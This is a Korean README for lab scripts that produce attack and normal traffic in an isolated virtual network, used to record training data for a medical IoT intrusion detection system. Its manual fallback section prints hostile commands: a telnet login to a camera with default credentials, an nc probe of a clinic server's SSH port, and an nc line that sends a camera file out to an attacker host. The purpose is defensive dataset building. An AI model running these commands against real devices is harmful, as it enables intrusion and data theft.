# WBS6 공격·정상 트래픽 스크립트

격리된 가상 실습망에서 IDS 학습용 녹화(run_A, run_B)를 만드는 스크립트다. 세 VM에서 각각 하나씩 돌린다.
스크립트는 키트에 이미 있는 도구만 쓴다(새로 설치하지 않는다).

| 스크립트 | 실행 VM | 하는 일 |
|---|---|---|
| `normal_admin.sh`  | admin (10.0.40.10)   | 관리자 정상 업무 300회 + 5분 백업(백그라운드) |
| `normal_remote.sh` | remote               | 원장 원격 보기(.50) + 설치업체 점검(.80) |
| `attack.sh`        | attacker (203.0.113.7) | 정찰→대입→확산→유출 + 시각 기록 4줄 |

**라벨은 출발지 IP로 자동**이다. 정상 트래픽(.40.10, .50, .80)은 시각 기록이 없어도 코드가 알아서
`정상-관리자`·`정상-원장원격`·`정상-업체점검`으로 나눈다. 그래서 **사람이 적을 시각 기록은 `attack.sh`가
만드는 공격 4줄뿐**이다.

## 스크립트를 VM에 넣기

키트 VM은 인터넷이 없다. 두 가지 방법 중 하나.

- **권장 (도훈·건식, 한 번만):** 키트 v2에 미리 넣어 배포한다. 빌드 폴더에서 각 VM을 `PERSIST=1`로 켜고
  `/root/`에 해당 스크립트를 두고 `lab_pack.sh v2`로 다시 묶는다. 그러면 해찬은 실행만 하면 된다.
- **빠른 시험 (지금 당장):** VM 콘솔에서 아래처럼 붙여 넣는다(스냅샷 모드라 끄면 사라지므로 녹화 때마다).
  ```sh
  cat > a.sh <<'EOF'
  (여기에 스크립트 내용을 붙여넣기)
  EOF
  ```

## 녹화 순서 (run_A, run_B 각각)

0) **녹화 직전에 VM을 전부 새로 켠다**(시계 때문). host(Ubuntu)에서:
   ```sh
   cd ~/projects/medical-iot-lightweight-nids/deploy/lab
   ./lab_down.sh
   PCAP=~/nids-lab/pcap/run_A ./lab_up.sh        # 두 번째는 run_B
   ```
1) **admin 콘솔**: `SRV_PW=<서버 비밀번호> RUN=A sh normal_admin.sh` — 녹화 끝까지 켜 둔다.
2) **remote 콘솔**: `RUN=A sh normal_remote.sh` — 원장·업체 정상 접속.
3) remote가 끝나면 **attacker 콘솔**: `RUN=A sh attack.sh` — 공격 4단계. 끝에 뜨는 **4줄을 복사**한다.
4) host에서 녹화를 닫고 정리:
   ```sh
   ./lab_down.sh                                 # 공유기를 꺼야 pcap이 닫힌다
   # 위에서 복사한 4줄을 run_A/timelog.csv로 저장한 뒤:
   ./lab_clean_pcap.sh ~/nids-lab/pcap/run_A     # clean/all.pcap 생성 (추출은 이 파일로)
   ```
5) run_B도 같은 순서로 `RUN=B`.

바쁘면 1·2를 백그라운드로 돌려도 된다: 명령 끝에 ` &`를 붙인다.

## 짧게 한 번 돌려보기 (5분)

`N=20 SRV_PW=... RUN=A sh normal_admin.sh` 와 `DOCTOR=2 VENDOR=3 WATCH=1 RUN=A sh normal_remote.sh`
로 줄이면 금방 끝난다. 실제 녹화는 기본값(300 / 12 / 30)으로 한다.

## 확산·유출이 pcap에 안 보이면 (손으로 대체)

`attack.sh`의 3·4단계는 카메라에 telnet으로 들어가 명령을 넣는다. 콘솔 타이밍 때문에 비면,
attacker 콘솔에서 카메라에 직접 로그인해 손으로 친다:
```sh
telnet 10.0.30.21            # admin / 1234 로 로그인
nc -w3 10.0.20.10 22         # 확산: 진료 서버 SSH 포트로 접속 시도
nc -w5 203.0.113.7 9000 < /var/www/localhost/htdocs/stream.bin   # 유출(외부에서 nc -l -p 9000 먼저)
```
단계 시작·끝 시각(`date +%s`)을 적어 timelog.csv의 해당 줄을 고친다.

## 주의
- 공격 트래픽은 이 가상 실습망 밖으로 나가지 않는다(인터넷 없음, 대상 주소 고정).
- flow CSV는 손으로 고치거나 섞지 않는다. 라벨·분할은 코드가 timelog.csv를 보고 붙인다.
- 비밀번호는 메신저로 받은 값을 환경 변수로만 넣는다. 화면 캡처·문서에 남기지 않는다.
